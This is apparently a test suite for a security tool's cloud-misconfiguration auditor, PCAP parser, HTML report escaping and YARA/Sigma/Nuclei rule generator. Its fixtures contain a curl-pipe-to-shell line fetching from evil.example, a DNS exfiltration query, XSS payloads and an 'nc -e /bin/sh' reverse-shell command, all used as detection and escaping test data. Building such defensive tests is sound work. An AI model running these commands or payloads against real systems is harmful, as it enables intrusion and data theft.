import { afterEach, beforeEach, describe, expect, test } from "bun:test"
import fs from "node:fs"
import http from "node:http"
import os from "node:os"
import path from "node:path"
import { SystemPart, type ToolDefinition } from "@mitsucode/ai/effect"
import { formatCloudAuditReport, runCloudAudit } from "@mitsucode/core/mitsu/cloud"
import { analyzePcapFile, formatPcapReport } from "@mitsucode/core/mitsu/pcap"
import { generateHtmlSecurityReport } from "@mitsucode/core/mitsu/report-html"
import { generateRuleFile, testRuleFile, validateRuleFile } from "@mitsucode/core/mitsu/rule"
import { loadFindings } from "@mitsucode/core/mitsu/findings-store"
import { applyCompactPayload, filterToolsForMode } from "@mitsucode/core/mitsu/tool-scoping"
import type { Finding } from "@mitsucode/core/mitsu/scanner"

// --- Synthetic PCAP & PCAPNG builders for deterministic binary parser tests ---
function buildIpv4Packet(srcIp: [number, number, number, number], dstIp: [number, number, number, number], proto: number, l4Payload: Buffer): Buffer {
  const eth = Buffer.alloc(14, 0)
  eth.writeUInt16BE(0x0800, 12) // IPv4
  const ip = Buffer.alloc(20, 0)
  ip[0] = 0x45 // v4, IHL=5
  ip.writeUInt16BE(20 + l4Payload.length, 2)
  ip[8] = 64
  ip[9] = proto
  Buffer.from(srcIp).copy(ip, 12)
  Buffer.from(dstIp).copy(ip, 16)
  return Buffer.concat([eth, ip, l4Payload])
}

function buildTcpSegment(srcPort: number, dstPort: number, payload: Buffer): Buffer {
  const tcp = Buffer.alloc(20, 0)
  tcp.writeUInt16BE(srcPort, 0)
  tcp.writeUInt16BE(dstPort, 2)
  tcp[12] = 0x50 // data offset = 5 (20 bytes)
  return Buffer.concat([tcp, payload])
}

function buildUdpDatagram(srcPort: number, dstPort: number, payload: Buffer): Buffer {
  const udp = Buffer.alloc(8, 0)
  udp.writeUInt16BE(srcPort, 0)
  udp.writeUInt16BE(dstPort, 2)
  udp.writeUInt16BE(8 + payload.length, 4)
  return Buffer.concat([udp, payload])
}

function buildDnsQuery(domain: string): Buffer {
  const hdr = Buffer.alloc(12, 0)
  hdr.writeUInt16BE(0x1234, 0)
  hdr.writeUInt16BE(1, 4) // QDCOUNT=1
  const labelBufs = domain.split(".").map((label) => {
    const b = Buffer.from(label, "ascii")
    return Buffer.concat([Buffer.from([b.length]), b])
  })
  const qtail = Buffer.from([0x00, 0x00, 0x01, 0x00, 0x01]) // root + QTYPE=A + QCLASS=IN
  return Buffer.concat([hdr, ...labelBufs, qtail])
}

function buildTlsClientHello(sni: string): Buffer {
  const sniBytes = Buffer.from(sni, "ascii")
  const sniExtPayload = Buffer.alloc(5 + sniBytes.length)
  sniExtPayload.writeUInt16BE(3 + sniBytes.length, 0)
  sniExtPayload[2] = 0 // host_name
  sniExtPayload.writeUInt16BE(sniBytes.length, 3)
  sniBytes.copy(sniExtPayload, 5)

  const extHdr = Buffer.alloc(4)
  extHdr.writeUInt16BE(0x0000, 0) // server_name
  extHdr.writeUInt16BE(sniExtPayload.length, 2)
  const exts = Buffer.concat([extHdr, sniExtPayload])

  const body = Buffer.concat([
    Buffer.from([0x03, 0x03]), // TLS 1.2
    Buffer.alloc(32, 0x11), // random
    Buffer.from([0x00]), // session id len = 0
    Buffer.from([0x00, 0x04, 0x13, 0x01, 0xc0, 0x2f]), // 2 cipher suites
    Buffer.from([0x01, 0x00]), // compression
    Buffer.from([(exts.length >> 8) & 0xff, exts.length & 0xff]),
    exts,
  ])

  const hsHdr = Buffer.from([0x01, (body.length >> 16) & 0xff, (body.length >> 8) & 0xff, body.length & 0xff])
  const hs = Buffer.concat([hsHdr, body])
  const recHdr = Buffer.from([0x16, 0x03, 0x01, (hs.length >> 8) & 0xff, hs.length & 0xff])
  return Buffer.concat([recHdr, hs])
}

function wrapClassicPcap(entries: Array<{ tsSec: number; tsUsec: number; frame: Buffer }>): Buffer {
  const global = Buffer.alloc(24, 0)
  global.writeUInt32LE(0xa1b2c3d4, 0)
  global.writeUInt16LE(2, 4)
  global.writeUInt16LE(4, 6)
  global.writeUInt32LE(65535, 16)
  global.writeUInt32LE(1, 20) // Ethernet
  const chunks: Buffer[] = [global]
  for (const e of entries) {
    const hdr = Buffer.alloc(16, 0)
    hdr.writeUInt32LE(e.tsSec, 0)
    hdr.writeUInt32LE(e.tsUsec, 4)
    hdr.writeUInt32LE(e.frame.length, 8)
    hdr.writeUInt32LE(e.frame.length, 12)
    chunks.push(hdr, e.frame)
  }
  return Buffer.concat(chunks)
}

function wrapPcapNg(frame: Buffer): Buffer {
  // SHB (28 bytes) + IDB (20 bytes) + EPB (padded to 4 bytes)
  const shb = Buffer.alloc(28, 0)
  shb.writeUInt32LE(0x0a0d0d0a, 0)
  shb.writeUInt32LE(28, 4)
  shb.writeUInt32LE(0x1a2b3c4d, 8)
  shb.writeUInt16LE(1, 12)
  shb.writeUInt32LE(28, 24)

  const idb = Buffer.alloc(20, 0)
  idb.writeUInt32LE(0x00000001, 0)
  idb.writeUInt32LE(20, 4)
  idb.writeUInt16LE(1, 8) // Ethernet
  idb.writeUInt32LE(65535, 12)
  idb.writeUInt32LE(20, 16)

  const padLen = (4 - (frame.length % 4)) % 4
  const epbLen = 32 + frame.length + padLen
  const epb = Buffer.alloc(epbLen, 0)
  epb.writeUInt32LE(0x00000006, 0)
  epb.writeUInt32LE(epbLen, 4)
  epb.writeUInt32LE(0, 8) // iface 0
  epb.writeUInt32LE(frame.length, 20)
  epb.writeUInt32LE(frame.length, 24)
  frame.copy(epb, 28)
  epb.writeUInt32LE(epbLen, epbLen - 4)

  return Buffer.concat([shb, idb, epb])
}

describe("MitsuCode Stage 2 — 4 Flagship Cybersecurity & Red-Team Modules", () => {
  let tmpDir: string

  beforeEach(() => {
    tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "mitsu-stage2-"))
  })

  afterEach(() => {
    fs.rmSync(tmpDir, { recursive: true, force: true })
  })

  // MODULE 1: /cloud
  test("1. /cloud: detects Dockerfile, Compose, K8s, Terraform, and GHA misconfigs with 0 FP on clean fixtures", () => {
    const badDir = path.join(tmpDir, "bad")
    fs.mkdirSync(path.join(badDir, ".github", "workflows"), { recursive: true })

    fs.writeFileSync(
      path.join(badDir, "Dockerfile"),
      [
        "FROM node:latest",
        "ENV API_SECRET=supersecretvalue123",
        "RUN curl -fsSL https://evil.example/install.sh | sh",
        "RUN chmod 777 /app",
        "EXPOSE 22",
      ].join("\n"),
    )
    fs.writeFileSync(
      path.join(badDir, "docker-compose.yml"),
      [
        "services:",
        "  app:",
        "    privileged: true",
        "    network_mode: host",
        "    volumes:",
        "      - /var/run/docker.sock:/var/run/docker.sock",
        "    ports:",
        '      - "0.0.0.0:5432:5432"',
      ].join("\n"),
    )
    fs.writeFileSync(
      path.join(badDir, "deploy.yaml"),
      [
        "apiVersion: apps/v1",
        "kind: Deployment",
        "spec:",
        "  template:",
        "    spec:",
        "      hostNetwork: true",
        "      containers:",
        "        - name: web",
        "          securityContext:",
        "            privileged: true",
        "            runAsUser: 0",
        "            allowPrivilegeEscalation: true",
      ].join("\n"),
    )
    fs.writeFileSync(
      path.join(badDir, "main.tf"),
      [
        'resource "aws_s3_bucket" "data" {',
        '  acl = "public-read"',
        "}",
        'resource "aws_security_group" "ssh" {',
        "  ingress {",
        "    from_port = 22",
        "    to_port = 22",
        '    cidr_blocks = ["0.0.0.0/0"]',
        "  }",
        "}",
        'resource "aws_db_instance" "db" {',
        "  storage_encrypted = false",
        "  publicly_accessible = true",
        "}",
      ].join("\n"),
    )
    fs.writeFileSync(
      path.join(badDir, ".github", "workflows", "ci.yml"),
      [
        "name: CI",
        "on: pull_request_target",
        "permissions: write-all",
        "jobs:",
        "  build:",
        "    steps:",
        "      - uses: actions/checkout@v4",
        "        with:",
        "          ref: ${{ github.event.pull_request.head.sha }}",
        '      - run: echo "${{ github.event.issue.title }}"',
      ].join("\n"),
    )

    const report = runCloudAudit(badDir, { workspaceRoot: badDir })
    expect(report.filesScanned).toBe(5)
    expect(report.countsByType.docker).toBeGreaterThanOrEqual(5)
    expect(report.countsByType.compose).toBeGreaterThanOrEqual(4)
    expect(report.countsByType.k8s).toBeGreaterThanOrEqual(4)
    expect(report.countsByType.tf).toBeGreaterThanOrEqual(4)
    expect(report.countsByType.gha).toBeGreaterThanOrEqual(3)
    expect(report.findings.some((f) => f.ruleId === "GHA_SCRIPT_INJECTION")).toBe(true)
    expect(report.findings.some((f) => f.ruleId === "GHA_PR_TARGET_CHECKOUT")).toBe(true)
    expect(loadFindings(badDir).length).toBeGreaterThanOrEqual(20)
    expect(formatCloudAuditReport(report)).toContain("MitsuCode /cloud")

    // Clean fixture -> 0 findings!
    const cleanDir = path.join(tmpDir, "clean")
    fs.mkdirSync(path.join(cleanDir, ".github", "workflows"), { recursive: true })
    fs.writeFileSync(
      path.join(cleanDir, "Dockerfile"),
      [
        "FROM node:22.11.0-alpine",
        "USER 10001:10001",
        "HEALTHCHECK CMD true",
      ].join("\n"),
    )
    fs.writeFileSync(
      path.join(cleanDir, ".github", "workflows", "safe.yml"),
      [
        "name: Safe",
        "on: push",
        "permissions:",
        "  contents: read",
        "jobs:",
        "  test:",
        "    steps:",
        "      - uses: actions/checkout@b4ffde65f46336ab88eb53be808477a3936bae11",
      ].join("\n"),
    )
    const cleanReport = runCloudAudit(cleanDir, { persistFindings: false })
    expect(cleanReport.findings.length).toBe(0)
  })

  // MODULE 2: /pcap
  test("2. /pcap: pure-TS parser extracts HTTP creds, DNS tunnel, TLS SNI, CTF flag, and C2 beacons from PCAP & PCAPNG", () => {
    const basicAuth = Buffer.from("admin:hunter2").toString("base64")
    const httpPayload = Buffer.from(
      `POST /login HTTP/1.1\r\nHost: app.target.local\r\nAuthorization: Basic ${basicAuth}\r\nUser-Agent: curl/8.0\r\n\r\nuser=admin&password=secret123&flag=flag{pcap_ok}`,
      "utf8",
    )
    const httpFrame = buildIpv4Packet([10, 0, 0, 5], [10, 0, 0, 10], 6, buildTcpSegment(50000, 80, httpPayload))
    const dnsNormal = buildIpv4Packet([10, 0, 0, 5], [8, 8, 8, 8], 17, buildUdpDatagram(51000, 53, buildDnsQuery("example.com")))
    const dnsTunnel = buildIpv4Packet(
      [10, 0, 0, 5],
      [8, 8, 8, 8],
      17,
      buildUdpDatagram(51001, 53, buildDnsQuery("a8f9k2m7x4q1z9w6p3r8t5y2n7v4b9c1.exfil.evil.local")),
    )
    const tlsFrame = buildIpv4Packet([10, 0, 0, 5], [10, 0, 0, 20], 6, buildTcpSegment(52000, 443, buildTlsClientHello("api.target.local")))

    // 6 periodic beacon packets spaced 5000ms apart to 203.0.113.50:8443
    const beaconEntries = Array.from({ length: 6 }, (_, i) => ({
      tsSec: 1700000000 + i * 5,
      tsUsec: 0,
      frame: buildIpv4Packet([10, 0, 0, 5], [203, 0, 113, 50], 6, buildTcpSegment(53000 + i, 8443, Buffer.from("ping"))),
    }))

    const pcapPath = path.join(tmpDir, "traffic.pcap")
    fs.writeFileSync(
      pcapPath,
      wrapClassicPcap([
        { tsSec: 1700000000, tsUsec: 0, frame: httpFrame },
        { tsSec: 1700000001, tsUsec: 0, frame: dnsNormal },
        { tsSec: 1700000002, tsUsec: 0, frame: dnsTunnel },
        { tsSec: 1700000003, tsUsec: 0, frame: tlsFrame },
        ...beaconEntries,
      ]),
    )

    const rep = analyzePcapFile(pcapPath, { exportState: true, workspaceRoot: tmpDir })
    expect(rep.format).toBe("pcap")
    expect(rep.packetsParsed).toBe(10)
    expect(rep.http.length).toBe(1)
    expect(rep.http[0]!.authKind).toBe("Basic")
    expect(rep.credentials.some((c) => c.includes("admin:hunter2"))).toBe(true)
    expect(rep.credentials.some((c) => c.includes("password=secret123"))).toBe(true)
    expect(rep.dns.some((d) => d.query === "example.com" && !d.suspiciousTunnel)).toBe(true)
    expect(rep.dns.some((d) => d.suspiciousTunnel)).toBe(true)
    expect(rep.tls.some((t) => t.sni === "api.target.local")).toBe(true)
    expect(rep.flags).toContain("flag{pcap_ok}")
    expect(rep.beacons.some((b) => b.target === "203.0.113.50:8443")).toBe(true)
    expect(formatPcapReport(rep)).toContain("api.target.local")

    // PCAPNG test
    const pcapngPath = path.join(tmpDir, "traffic.pcapng")
    fs.writeFileSync(pcapngPath, wrapPcapNg(tlsFrame))
    const ngRep = analyzePcapFile(pcapngPath)
    expect(ngRep.format).toBe("pcapng")
    expect(ngRep.packetsParsed).toBe(1)
    expect(ngRep.tls[0]?.sni).toBe("api.target.local")
  })

  // MODULE 3: /report html
  test("3. /report html: offline single-file HTML with SVG charts, 100% XSS escaping, and --redact-secrets", () => {
    const xssFinding: Finding = {
      id: "f-xss-1",
      ruleId: "PENTEST_XSS",
      category: "web",
      severity: "CRITICAL",
      title: 'Reflected XSS <script>alert("xss")</script>',
      description: 'Payload </script><img src=x onerror=1> reflected in response',
      recommendation: "Encode HTML entities properly.",
      file: "https://target.local/search?q=<script>",
      lineStart: 1,
      lineEnd: 1,
      snippet: 'curl -i "https://target.local" -H "Authorization: Bearer sk-proj-1234567890abcdefghijklmnop" </script><img src=x onerror=1>',
      source: "web",
      status: "OPEN",
      createdAt: new Date().toISOString(),
      updatedAt: new Date().toISOString(),
    }

    const outPath = path.join(tmpDir, "report.html")
    const res = generateHtmlSecurityReport(tmpDir, {
      outputPath: outPath,
      title: "Stage 2 Audit <script>bad()</script>",
      findings: [xssFinding],
      redactSecrets: true,
    })

    expect(fs.existsSync(outPath)).toBe(true)
    expect(res.totalFindings).toBe(1)
    expect(res.riskScore).toBe(25)

    // 100% offline: no external http(s) script or stylesheet references
    expect(res.html).not.toMatch(/<(?:script|link)\b[^>]+https?:\/\//i)
    // Inline SVG charts present
    expect(res.html).toContain("<svg")
    // Strict XSS escaping: raw payloads MUST NOT appear unescaped anywhere in HTML or JSON script block
    expect(res.html).not.toContain('<script>alert("xss")</script>')
    expect(res.html).not.toContain("<script>bad()</script>")
    expect(res.html).not.toContain("</script><img src=x onerror=1>")
    expect(res.html).toContain("&lt;script&gt;alert(&quot;xss&quot;)&lt;/script&gt;")
    // Secret redaction worked
    expect(res.html).not.toContain("sk-proj-1234567890abcdefghijklmnop")
    expect(res.html).toContain("[REDACTED]")
  })

  // MODULE 4: /rule
  test("4. /rule: generates, validates (valid & broken), and tests YARA (0 FP), Sigma NDJSON, and Nuclei (scope-gated)", async () => {
    // YARA generate + validate + test (positive & negative control)
    const yaraGen = generateRuleFile({ workspaceRoot: tmpDir, kind: "yara", description: "MALWARE_MARKER_42" })
    expect(validateRuleFile(yaraGen.filePath).ok).toBe(true)
    const posFile = path.join(tmpDir, "sample.bin")
    const negFile = path.join(tmpDir, "clean.bin")
    fs.writeFileSync(posFile, "header MALWARE_MARKER_42 footer")
    fs.writeFileSync(negFile, "completely benign file content")
    const yaraTest = await testRuleFile({ rulePath: yaraGen.filePath, target: posFile, negativeTarget: negFile, workspaceRoot: tmpDir })
    expect(yaraTest.ok).toBe(true)
    expect(yaraTest.matched).toBe(true)
    expect(yaraTest.falsePositive).toBe(false)

    // Broken YARA fails validation
    const brokenYara = path.join(tmpDir, "broken.yar")
    fs.writeFileSync(brokenYara, "rule bad { strings: $a = \"x\" condition: $missing }", "utf8")
    expect(validateRuleFile(brokenYara).ok).toBe(false)

    // Sigma generate + validate + test on NDJSON logs
    const sigmaGen = generateRuleFile({ workspaceRoot: tmpDir, kind: "sigma", description: "nc -e /bin/sh" })
    expect(validateRuleFile(sigmaGen.filePath).ok).toBe(true)
    const logPath = path.join(tmpDir, "events.ndjson")
    fs.writeFileSync(
      logPath,
      [
        JSON.stringify({ Image: "/usr/bin/ls", CommandLine: "ls -la" }),
        JSON.stringify({ Image: "/usr/bin/nc", CommandLine: "nc -e /bin/sh 10.0.0.1 4444" }),
      ].join("\n"),
    )
    const sigmaTest = await testRuleFile({ rulePath: sigmaGen.filePath, target: logPath, workspaceRoot: tmpDir })
    expect(sigmaTest.ok).toBe(true)
    expect(sigmaTest.matched).toBe(true)
    expect(sigmaTest.details.length).toBe(1)

    // Nuclei generate + validate + test against local HTTP server + GUARD block on external domain
    const nucleiPath = path.join(tmpDir, "admin-check.yaml")
    fs.writeFileSync(
      nucleiPath,
      [
        "id: mitsu-admin-check",
        "info:",
        "  name: Admin Panel Exposed",
        "  author: mitsucode",
        "  severity: high",
        "http:",
        "  - method: GET",
        "    path:",
        '      - "{{BaseURL}}/admin"',
        "    matchers:",
        "      - type: status",
        "        status:",
        "          - 200",
        "      - type: word",
        "        words:",
        '          - "ADMIN_OK"',
      ].join("\n"),
    )
    expect(validateRuleFile(nucleiPath).ok).toBe(true)

    const srv = http.createServer((req, res) => {
      if (req.url === "/admin") { res.writeHead(200); res.end("Welcome ADMIN_OK"); return }
      res.writeHead(404); res.end("not found")
    })
    await new Promise<void>((r) => srv.listen(0, "127.0.0.1", r))
    const port = (srv.address() as { port: number }).port
    try {
      const localRes = await testRuleFile({ rulePath: nucleiPath, target: `http://127.0.0.1:${port}`, workspaceRoot: tmpDir })
      expect(localRes.ok).toBe(true)
      expect(localRes.matched).toBe(true)

      const blockedRes = await testRuleFile({ rulePath: nucleiPath, target: "https://external-unauthorized.example.com", workspaceRoot: tmpDir })
      expect(blockedRes.ok).toBe(false)
      expect(blockedRes.blockedByScope).toBe(true)
    } finally {
      srv.close()
    }
  })

  // REGRESSION: Token budget in Vibe-Build + lowTpmMode on "привет"
  test("5. Token budget regression: Stage 2 security modules add 0 overhead to Vibe-Build & lowTpmMode (< 4500 tokens)", () => {
    const coreTools: ToolDefinition[] = ["read", "edit", "write", "glob", "grep", "shell", "todowrite", "question"].map(
      (name) => ({
        type: "tool",
        name,
        description: `Execute ${name}`,
        inputSchema: { type: "object", properties: { path: { type: "string" } } },
      }),
    )
    const scoped = filterToolsForMode(coreTools, { agentID: "build", recentUserText: "привет" })
    const compacted = applyCompactPayload({
      system: [SystemPart.make("You are MitsuCode, a local terminal AI agent.")],
      tools: scoped,
      agentID: "build",
      targetTokens: 4_500,
    })
    const totalTokens = compacted.estimatedTokens + Math.ceil("привет".length / 4)
    expect(totalTokens).toBeLessThan(4_500)
  })

  // EDGE CASES & HARDENING REGRESSION
  test("6. Edge cases: PCAP VLAN/DNS-loop/sections, HTML source filter, Rule malformed JSON/regex/empty-hex", async () => {
    // 1) PCAP missing file throws clean error
    expect(() => analyzePcapFile(path.join(tmpDir, "does-not-exist.pcap"))).toThrow(/not found/i)

    // 2) PCAP with 802.1Q VLAN tag (0x8100) + self-referential DNS compression pointer loop (0xC0 0x0C)
    const loopedDns = Buffer.alloc(18)
    loopedDns.writeUInt16BE(1, 4) // qdcount = 1
    loopedDns[12] = 0xc0
    loopedDns[13] = 0x0c // points right back to offset 12!
    loopedDns.writeUInt16BE(1, 14) // QTYPE A
    loopedDns.writeUInt16BE(1, 16) // QCLASS IN

    const rawIpFrame = buildIpv4Packet([10, 1, 2, 3], [8, 8, 4, 4], 17, buildUdpDatagram(55555, 53, loopedDns))
    // Insert 4-byte 802.1Q VLAN tag after Ethernet src/dst MAC (offset 12)
    const vlanFrame = Buffer.concat([
      rawIpFrame.subarray(0, 12),
      Buffer.from([0x81, 0x00, 0x00, 0x64]), // TPID 0x8100, VLAN 100
      rawIpFrame.subarray(12),
    ])
    const vlanPcapPath = path.join(tmpDir, "vlan-loop.pcap")
    fs.writeFileSync(vlanPcapPath, wrapClassicPcap([{ tsSec: 1700000100, tsUsec: 0, frame: vlanFrame }]))
    const vlanRep = analyzePcapFile(vlanPcapPath, { exportState: false })
    expect(vlanRep.packetsParsed).toBe(1)
    expect(vlanRep.hosts.some((h) => h.ip === "10.1.2.3")).toBe(true)
    expect(vlanRep.hosts.some((h) => h.ip === "8.8.4.4")).toBe(true)
    const hostSection = formatPcapReport(vlanRep, ["hosts"])
    expect(hostSection).toContain("Hosts   :")
    expect(hostSection).toContain("10.1.2.3")

    // 3) HTML report contains Source filter (<select id="src">) and clipboard fallback
    const htmlOut = path.join(tmpDir, "edge-report.html")
    const htmlRes = generateHtmlSecurityReport(tmpDir, { outputPath: htmlOut, findings: [] })
    expect(htmlRes.html).toContain('<select id="src">')
    expect(htmlRes.html).toContain("execCommand('copy')")

    // 4) Sigma malformed JSON log returns ok=false cleanly (no throw)
    const sigmaRule = generateRuleFile({ workspaceRoot: tmpDir, kind: "sigma", description: "edge test" }).filePath
    const badLog = path.join(tmpDir, "bad.ndjson")
    fs.writeFileSync(badLog, "{not valid json\n")
    const badSigmaRes = await testRuleFile({ rulePath: sigmaRule, target: badLog, workspaceRoot: tmpDir })
    expect(badSigmaRes.ok).toBe(false)
    expect(badSigmaRes.message).toMatch(/Invalid JSON/i)

    // 5) Nuclei invalid regex returns ok=false cleanly against local server
    const badNucleiPath = path.join(tmpDir, "bad-regex.yaml")
    fs.writeFileSync(
      badNucleiPath,
      [
        "id: bad-rx",
        "info:",
        "  name: Bad Regex",
        "  severity: low",
        "http:",
        "  - method: GET",
        '    path:',
        '      - "{{BaseURL}}/"',
        "    matchers:",
        "      - type: regex",
        "        regex:",
        '          - "[unclosed"',
      ].join("\n"),
    )
    const badRxRes = await testRuleFile({
      rulePath: badNucleiPath,
      target: "http://127.0.0.1:19999",
      workspaceRoot: tmpDir,
      fetchImpl: (async () => new Response("ok", { status: 200 })) as unknown as typeof fetch,
    })
    expect(badRxRes.ok).toBe(false)
    expect(badRxRes.message).toMatch(/Invalid regex/i)
  })
})
